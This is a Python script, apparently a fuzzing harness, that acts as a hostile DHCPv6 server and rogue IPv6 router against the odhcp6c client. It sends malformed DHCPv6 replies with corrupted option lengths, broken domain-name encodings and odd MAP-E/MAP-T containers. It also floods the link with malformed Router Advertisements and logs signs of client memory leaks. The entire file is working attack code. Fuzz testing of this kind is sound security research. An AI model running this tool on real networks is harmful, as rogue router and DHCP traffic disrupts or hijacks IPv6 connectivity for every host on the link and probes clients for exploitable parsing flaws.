#!/usr/bin/env python3
# Hostile DHCPv6 server + rogue router for odhcp6c abuse.
# Answers SOLICIT/REQUEST/RENEW/REBIND/INFO-REQUEST with mutated replies and
# floods the link with mutated Router Advertisements. Pure stdlib.
import os, socket, struct, sys, time, random

IFACE = sys.argv[1] if len(sys.argv) > 1 else "odh-s"
SCEN  = os.environ.get("SCEN", "mix")
SEED  = int(os.environ.get("SEED", "0")) or random.randrange(1 << 30)
rnd   = random.Random(SEED)
print("fuzzsrv iface=%s scen=%s seed=%d" % (IFACE, SCEN, SEED), flush=True)

IDX = socket.if_nametoindex(IFACE)

# ---- option/message builders ----
def o(code, data):            # DHCPv6 option
    return struct.pack("!HH", code, len(data)) + data

def maybe_corrupt_optlen(buf):
    """Randomly rewrite a random option's length field to be too big/small."""
    if len(buf) < 4 or rnd.random() > 0.5:
        return buf
    b = bytearray(buf)
    # pick the leading option
    bad = rnd.choice([0, 1, 0xffff, len(b) + 50, rnd.randrange(0, 0xffff)])
    struct.pack_into("!H", b, 2, bad & 0xffff)
    return bytes(b)

D6_SOLICIT, D6_ADVERTISE, D6_REQUEST, D6_REPLY = 1, 2, 3, 7
D6_RENEW, D6_REBIND, D6_INFORMATION_REQUEST = 5, 6, 11
D6O_CLIENTID, D6O_SERVERID, D6O_IA_NA, D6O_IA_TA = 1, 2, 3, 4
D6O_IAADDR, D6O_ORO, D6O_STATUS, D6O_IA_PD, D6O_IAPREFIX = 5, 6, 13, 25, 26
D6O_DNS_SERVERS, D6O_DOMAIN_LIST, D6O_SNTP, D6O_NTP = 23, 24, 31, 56
D6O_AFTR_NAME, D6O_PD_EXCLUDE = 64, 67
D6O_S46_RULE, D6O_S46_BR, D6O_S46_DMR, D6O_S46_V4V6BIND = 89, 90, 91, 92
D6O_S46_PORTPARAMS = 93
D6O_S46_CONT_MAPE, D6O_S46_CONT_MAPT, D6O_S46_CONT_LW = 94, 95, 96
D6O_CAPTIVE = 103

SERVERID = b"\x00\x03\x00\x01\x02\x00\x00\x00\x00\x01"

def ia_addr(addr, pref=4, valid=8, sub=b""):
    body = socket.inet_pton(socket.AF_INET6, addr) + struct.pack("!II", pref, valid) + sub
    return o(D6O_IAADDR, body)

def ia_prefix(plen, pfx, pref=600, valid=1200, sub=b""):
    body = struct.pack("!IIB", pref, valid, plen) + socket.inet_pton(socket.AF_INET6, pfx) + sub
    return o(D6O_IAPREFIX, body)

def fuzz_bytes(n):
    return bytes(rnd.randrange(256) for _ in range(n))

# ---- S46 (MAP) container builders — a rich, little-reviewed TLV surface ----
def s46_portparams(offset=6, psid_len=0, psid=0):
    return o(D6O_S46_PORTPARAMS, struct.pack("!BBH", offset, psid_len, psid))

def s46_rule(ea_len=16, pfx4_len=24, ipv4=b"\xc0\x00\x02\x00", pfx6_len=64,
             pfx6=b"\x20\x01\x0d\xb8" + b"\x00" * 12, sub=b"", flags=1):
    body = struct.pack("!BBB", flags, ea_len, pfx4_len) + ipv4 + struct.pack("!B", pfx6_len) + pfx6 + sub
    return o(D6O_S46_RULE, body)

def s46_dmr(pfx6_len=96, pfx6=b"\x20\x01\x0d\xb8" + b"\x00" * 8):
    return o(D6O_S46_DMR, struct.pack("!B", pfx6_len) + pfx6)

def s46_br(addr="2001:db8::1"):
    return o(D6O_S46_BR, socket.inet_pton(socket.AF_INET6, addr))

def mape(rules_sub=b"", br_sub=b""):
    return o(D6O_S46_CONT_MAPE, rules_sub + br_sub)

def mapt(rules_sub=b"", dmr_sub=b""):
    return o(D6O_S46_CONT_MAPT, rules_sub + dmr_sub)

# ---- domain-search / FQDN encoding, incl. hostile forms ----
def dn(labels):
    out = b""
    for l in labels:
        out += bytes([len(l)]) + l.encode()
    return out + b"\x00"

def dns_search_mut():
    kind = rnd.randrange(6)
    if kind == 0:   # valid
        return dn(["example", "com"])
    if kind == 1:   # label len > remaining (overrun)
        return bytes([63]) + b"abc"
    if kind == 2:   # compression pointer into the void
        return b"\xc0\x40"
    if kind == 3:   # never-terminated chain of max labels
        return (bytes([1]) + b"a") * 120
    if kind == 4:   # label 0x3f exactly at edge, truncated
        return bytes([63]) + b"a" * 10
    return fuzz_bytes(rnd.randrange(1, 40))

# ---- build a (mutated) DHCPv6 reply body for a given client xid/clientid ----
def build_reply(msgtype, xid, clientid):
    body = bytes([msgtype]) + xid
    body += o(D6O_CLIENTID, clientid)
    body += o(D6O_SERVERID, SERVERID)

    # IA_NA with an address
    na_sub = b""
    ia_na = o(D6O_IA_NA, b"\x11\x22\x33\x44" + struct.pack("!II", 1, 2) +
              ia_addr("2001:db8:1::1000"))
    body += ia_na

    # IA_PD with a prefix (+ sometimes prefix-exclude / portparams noise)
    pd_sub = ia_prefix(56, "2001:db8:aa00::")
    body += o(D6O_IA_PD, b"\x55\x66\x77\x88" + struct.pack("!II", 1, 2) + pd_sub)

    # a grab-bag of option surfaces, each sometimes mutated
    r = rnd.random
    # DNS servers (sometimes non-16-multiple)
    if r() < 0.7:
        n = rnd.choice([16, 16, 15, 1, 17, 32, 200 * 16, rnd.randrange(0, 64)])
        body += o(D6O_DNS_SERVERS, fuzz_bytes(n))
    # domain search (hostile name forms)
    if r() < 0.7:
        body += o(D6O_DOMAIN_LIST, dns_search_mut())
    # AFTR name (also a domain name)
    if r() < 0.4:
        body += o(D6O_AFTR_NAME, dns_search_mut())
    # SNTP / NTP
    if r() < 0.3:
        body += o(D6O_SNTP, fuzz_bytes(rnd.choice([16, 15, 1, 20])))
    if r() < 0.3:
        body += o(D6O_NTP, fuzz_bytes(rnd.randrange(0, 40)))
    # captive portal (URI)
    if r() < 0.3:
        body += o(D6O_CAPTIVE, fuzz_bytes(rnd.choice([0, 1, 2, 300])))
    # status code (sometimes huge message)
    if r() < 0.3:
        body += o(D6O_STATUS, struct.pack("!H", rnd.randrange(7)) + fuzz_bytes(rnd.choice([0, 1, 500])))
    # S46 MAP-E / MAP-T containers — the rich surface
    if r() < 0.6:
        mapkind = rnd.randrange(4)
        if mapkind == 0:
            rule = s46_rule(ea_len=rnd.choice([0, 16, 48, 255]),
                            pfx4_len=rnd.choice([0, 24, 32, 255]),
                            pfx6_len=rnd.choice([0, 64, 128, 255]),
                            sub=s46_portparams(psid_len=rnd.choice([0, 8, 16, 255])))
            body += mape(rules_sub=rule, br_sub=s46_br())
        elif mapkind == 1:
            body += mapt(rules_sub=s46_rule(pfx6_len=rnd.choice([0, 64, 255])),
                         dmr_sub=s46_dmr(pfx6_len=rnd.choice([0, 96, 128, 255])))
        elif mapkind == 2:
            # truncated/odd container payload
            body += o(rnd.choice([D6O_S46_CONT_MAPE, D6O_S46_CONT_MAPT, D6O_S46_CONT_LW]),
                      fuzz_bytes(rnd.randrange(0, 20)))
        else:
            # rule with sub-option length lying past the container
            body += o(D6O_S46_CONT_MAPE, o(D6O_S46_RULE, fuzz_bytes(3)) + fuzz_bytes(2))
    # prefix-exclude sometimes appended raw
    if r() < 0.2:
        body += o(D6O_PD_EXCLUDE, fuzz_bytes(rnd.choice([0, 1, 2, 17])))

    # final whole-packet corruptions
    if r() < 0.25:
        body = maybe_corrupt_optlen(body)
    return body

# ---- ICMPv6 Router Advertisement (ra.c surface) ----
ICMP6_RA = 134
def ra_opt(t, units_payload):
    # option: type, len(in 8-octet units incl header), payload padded
    total = 2 + len(units_payload)
    lenu = (total + 7) // 8
    if lenu > 255:          # 8-bit len field can't exceed 255 on the wire
        lenu = 255
        units_payload = units_payload[: 255 * 8 - 2]
        total = 2 + len(units_payload)
    pad = lenu * 8 - total
    return bytes([t & 0xff, lenu]) + units_payload + b"\x00" * max(0, pad)

def ra_opt_raw(t, lenu, payload):
    # fully controlled len field (may mismatch payload) — abuse
    return bytes([t & 0xff, lenu & 0xff]) + payload

def build_ra():
    # RA header: cur_hop, flags, router_lifetime, reachable, retrans
    body = struct.pack("!BBHII", 64, 0x80, 1800, 0, 0)
    r = rnd.random
    # PIO (type 3): prefix info, 30 bytes payload -> len 4
    if r() < 0.8:
        plen = rnd.choice([64, 0, 128, 255])
        pio = struct.pack("!BBII", plen, 0xc0, 2592000, 604800) + b"\x00\x00\x00\x00"
        pio += b"\x20\x01\x0d\xb8" + b"\x00" * 12
        if r() < 0.3:
            body += ra_opt_raw(3, rnd.choice([0, 1, 2, 5, 255]), pio)  # bad len
        else:
            body += bytes([3, 4]) + pio
    # RDNSS (type 25): reserved + lifetime + N*16 addrs
    if r() < 0.6:
        naddr = rnd.choice([1, 0, 3, 200])
        pl = b"\x00\x00" + struct.pack("!I", 600) + fuzz_bytes(naddr * 16)
        if r() < 0.4:
            body += ra_opt_raw(25, rnd.choice([0, 1, 3, 255]), pl)
        else:
            body += ra_opt(25, pl)
    # DNSSL (type 31): reserved + lifetime + domain names
    if r() < 0.6:
        pl = b"\x00\x00" + struct.pack("!I", 600) + dns_search_mut()
        if r() < 0.4:
            body += ra_opt_raw(31, rnd.choice([0, 1, 255]), pl)
        else:
            body += ra_opt(31, pl)
    # Route information (type 24): prefixlen + flags + lifetime + prefix(0/8/16)
    if r() < 0.5:
        plen = rnd.choice([0, 64, 128, 255])
        pfxb = rnd.choice([b"", b"\x20\x01\x0d\xb8", b"\x20\x01\x0d\xb8" + b"\x00" * 12])
        pl = struct.pack("!BBI", plen, 0, 600) + pfxb
        if r() < 0.5:
            body += ra_opt_raw(24, rnd.choice([0, 1, 2, 3, 255]), pl)
        else:
            body += ra_opt(24, pl)
    # MTU (type 5)
    if r() < 0.3:
        body += ra_opt_raw(5, rnd.choice([1, 0, 255]), struct.pack("!I", rnd.randrange(1 << 32)) + b"\x00\x00")
    # captive portal (type 37)
    if r() < 0.3:
        body += ra_opt(37, fuzz_bytes(rnd.choice([0, 1, 300])))
    # a zero-length option to probe the iterator (len=0 => non-advance?)
    if r() < 0.2:
        body += bytes([rnd.choice([3, 24, 25, 31, 200]), 0])
    return body

def icmp6_checksum(src, dst, body):
    pseudo = socket.inet_pton(socket.AF_INET6, src) + socket.inet_pton(socket.AF_INET6, dst)
    pseudo += struct.pack("!I", len(body)) + b"\x00\x00\x00" + bytes([58])
    data = pseudo + body
    if len(data) % 2: data += b"\x00"
    s = 0
    for i in range(0, len(data), 2):
        s += (data[i] << 8) + data[i + 1]
    s = (s >> 16) + (s & 0xffff); s += (s >> 16)
    return (~s) & 0xffff

# raw ICMPv6 socket for RA
raw = socket.socket(socket.AF_INET6, socket.SOCK_RAW, socket.IPPROTO_ICMPV6)
raw.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_MULTICAST_HOPS, 255)
raw.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_MULTICAST_IF, struct.pack("I", IDX))

def send_ra(dst="ff02::1"):
    try:
        rabody = build_ra()
        full = bytes([ICMP6_RA, 0]) + b"\x00\x00" + rabody
        raw.sendto(full, (dst, 0, 0, IDX))
    except Exception as e:
        print("RA-skip %r" % e, flush=True)

# DHCPv6 server socket
srv = socket.socket(socket.AF_INET6, socket.SOCK_DGRAM)
srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
srv.bind(("::", 547, 0, IDX))
mreq = socket.inet_pton(socket.AF_INET6, "ff02::1:2") + struct.pack("I", IDX)
srv.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_JOIN_GROUP, mreq)
srv.settimeout(0.3)

def parse_clientid(payload):
    i = 4
    cid = b"\x00\x03\x00\x01\x02\x00\x00\x00\x00\x02"
    while i + 4 <= len(payload):
        c, l = struct.unpack("!HH", payload[i:i + 4])
        v = payload[i + 4:i + 4 + l]
        if c == D6O_CLIENTID:
            cid = v
        if c == D6O_IA_NA:               # dump the client's own IA_NA tail
            tail = v[12:]
            if tail and any(b != 0 for b in tail):
                print("LEAK mt=%d IA_NA tail%d=%s" % (payload[0], len(tail), tail.hex()), flush=True)
        i += 4 + l
    return cid

sent = 0
t0 = time.time()
# flood RAs continuously + answer DHCPv6
RA_OFF = os.environ.get("RA_OFF", "") == "1"
RA_PER_LOOP = int(os.environ.get("RA_PER_LOOP", "5"))
while True:
    # blast several RAs each loop (abuse ra.c hard)
    if not RA_OFF:
        for _ in range(RA_PER_LOOP):
            try:
                send_ra()
            except OSError:
                pass
    try:
        data, frm = srv.recvfrom(4096)
        print("recv type=%d from=%s len=%d" % (data[0] if data else -1, frm[0], len(data)), flush=True)
    except socket.timeout:
        if time.time() - t0 > 3600:
            break
        continue
    if not data:
        continue
    mtype = data[0]
    xid = data[1:4]
    cid = parse_clientid(data)
    try:
        if mtype == D6_SOLICIT:
            reply = build_reply(D6_ADVERTISE, xid, cid)
        else:
            reply = build_reply(D6_REPLY, xid, cid)
    except Exception as e:
        print("build-skip %r" % e, flush=True)
        continue
    try:
        srv.sendto(reply, frm)
        sent += 1
        if sent % 20 == 0:
            print("sent %d replies, flooding RAs (seed=%d)" % (sent, SEED), flush=True)
    except OSError:
        pass
